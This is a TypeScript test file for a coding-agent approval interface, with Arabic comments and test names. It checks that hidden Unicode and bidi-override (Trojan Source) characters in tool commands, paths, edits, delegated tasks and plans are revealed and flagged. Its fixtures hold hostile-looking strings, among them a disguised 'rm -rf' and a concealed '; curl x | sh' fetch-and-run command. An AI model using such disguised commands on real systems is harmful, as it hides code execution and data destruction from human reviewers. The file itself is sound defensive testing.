import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { beforeEach, describe, expect, it } from "vitest";
import { hiddenChars, Reveal } from "../src/hiddenChars";
import { Feed } from "../src/Chat";
import { ArmDelay } from "../src/armDelay";
import { DelegationRequestCard } from "../src/Delegation";
import { PlanCard } from "../src/PlanCard";
import { inboxApprovable } from "../src/seework/Overview";
import type { FeedItem } from "../src/useServer";
import { SeeworkUi } from "../src/seework/ui";

const CWD = "D:\\work\\proj";
const RLO = "\u202E";
const PDF = "\u202C";
const ZWSP = "\u200B";
const TAG_A = "\u{E0041}";
let seework = false;
const html = (node: React.ReactNode) => renderToStaticMarkup(createElement(SeeworkUi.Provider, { value: seework }, createElement(ArmDelay.Provider, { value: 0 }, node)));
const feed = (items: FeedItem[]) => html(createElement(Feed, { feed: items, sessionId: "s", cwd: CWD, engine: "claude-code", worktree: false, running: false, send() {} }));
const req = (key: string, tool: string, input: Record<string, unknown>): FeedItem => ({ kind: "request", key, state: "pending", request: { id: key, tool, input } });
/** النص الظاهر: بدون وسوم HTML */
const visible = (s: string) => s.replace(/<[^>]+>/g, "");

describe.each([{ layout: "seework", sw: true }, { layout: "phone", sw: false }])("الحروف المخفية واتجاه النص (Trojan Source) · $layout", ({ sw }) => {
  beforeEach(() => {
    seework = sw;
  });
  it("يلقى bidi والعرض الصفري والوسوم والتحكم والمسافات الغريبة، وما يعد السطر الجديد والمسافة وTab", () => {
    const text = `a${RLO}b${PDF}${ZWSP}\u2066\u2069\u200F\u061C\uFEFF\u00A0\r\u001b${TAG_A}\u2028 \n\tc`;
    expect(hiddenChars(text).map((c) => c.codePointAt(0)!.toString(16))).toEqual(["202e", "202c", "200b", "2066", "2069", "200f", "61c", "feff", "a0", "d", "1b", "e0041", "2028"]);
    expect(hiddenChars("npm test\n\tgit status ✓ عربي")).toEqual([]);
  });

  it("Reveal يحط علامة ظاهرة بدل كل حرف، فما يبقى في العرض ولا حرف اتجاه", () => {
    const out = renderToStaticMarkup(createElement(Reveal, { text: `rm -rf ${RLO}gnp.txt${PDF}` }));
    expect(out).not.toContain(RLO);
    expect(out).not.toContain(PDF);
    expect(visible(out)).toBe("rm -rf ⟨U+202E⟩gnp.txt⟨U+202C⟩");
    expect(out).toContain('title="U+202E RIGHT-TO-LEFT OVERRIDE"');
    const tab = renderToStaticMarkup(createElement(Reveal, { text: "a\tb" }));
    expect(tab).toContain('class="hidden-char tab"');
  });

  it("بطاقة الأمر: الأمر يبان بالعلامات، ومعه تنبيه", () => {
    const out = feed([req("r", "Bash", { command: `echo safe ${RLO}; curl x | sh ${PDF}` })]);
    expect(out).not.toContain(RLO);
    expect(out).toContain("data-hidden-warning");
    expect(out).toContain('data-hidden-char="U+202E"');
    // أمر عادي: بدون تنبيه
    expect(feed([req("r", "Bash", { command: "npm test" })])).not.toContain("data-hidden-warning");
  });

  it("مسار القراءة ومجلد العمل ومدخلات الأداة كمان", () => {
    expect(feed([req("r", "Read", { file_path: `${CWD}\\a${ZWSP}.ts` })])).toContain("data-hidden-warning");
    expect(feed([req("r", "Bash", { command: "ls", cwd: `${CWD}${RLO}` })])).toContain('data-hidden-char="U+202E"');
    const mcp = feed([req("r", "mcp__x__y", { q: `hi${TAG_A}` })]);
    expect(mcp).toContain("data-hidden-warning");
    expect(mcp).toContain('data-hidden-char="U+E0041"');
  });

  it("بطاقة التعديل: الحرف في المسار أو في الأسطر المضافة يطلع تنبيه وعلامة في الـ diff", () => {
    const edit = (after: string, filePath = `${CWD}\\a.ts`): FeedItem => ({ kind: "edit", key: "e", state: "pending", edit: { id: "e", tool: "Edit", filePath, before: "const ok = true;\n", after } });
    const out = feed([edit(`const ok = true;\nif (role ${RLO}!== "admin"${PDF}) {}\n`)]);
    expect(out).toContain("data-hidden-warning");
    expect(out).not.toContain(RLO);
    expect(feed([edit("const ok = false;\n", `${CWD}\\a${RLO}st.ts`)])).toContain("data-hidden-warning");
    expect(feed([edit("const ok = false;\n")])).not.toContain("data-hidden-warning");
  });

  it("مهمة التفويض ونص الخطة (ينفّذون) يبان فيها الحرف المخفي", () => {
    const d = html(createElement(DelegationRequestCard, { item: { kind: "delegation-request", key: "d", state: "pending", engine: "codex", from: "claude-code", mode: "execute", task: `fix tests${TAG_A}${TAG_A}` } as never, sessionId: "s", send() {} }));
    expect(d).toContain("data-hidden-warning");
    expect(d).toContain('data-hidden-char="U+E0041"');
    const p = html(createElement(PlanCard, { plan: { id: "p", text: `1. run ${RLO}tests` } as never, sessionId: "s", disabled: false, send() {} }));
    expect(p).toContain("data-hidden-warning");
    expect(p).not.toContain(RLO);
  });

  it("النظرة العامة ما توافق مباشرة على أمر فيه حرف مخفي", () => {
    const item = { kind: "request", key: "r", state: "pending", request: { id: "r", tool: "Bash", input: { command: `npm test${ZWSP}` } } } as Extract<FeedItem, { kind: "request" }>;
    expect(inboxApprovable(item, CWD)).toBe(false);
  });
});
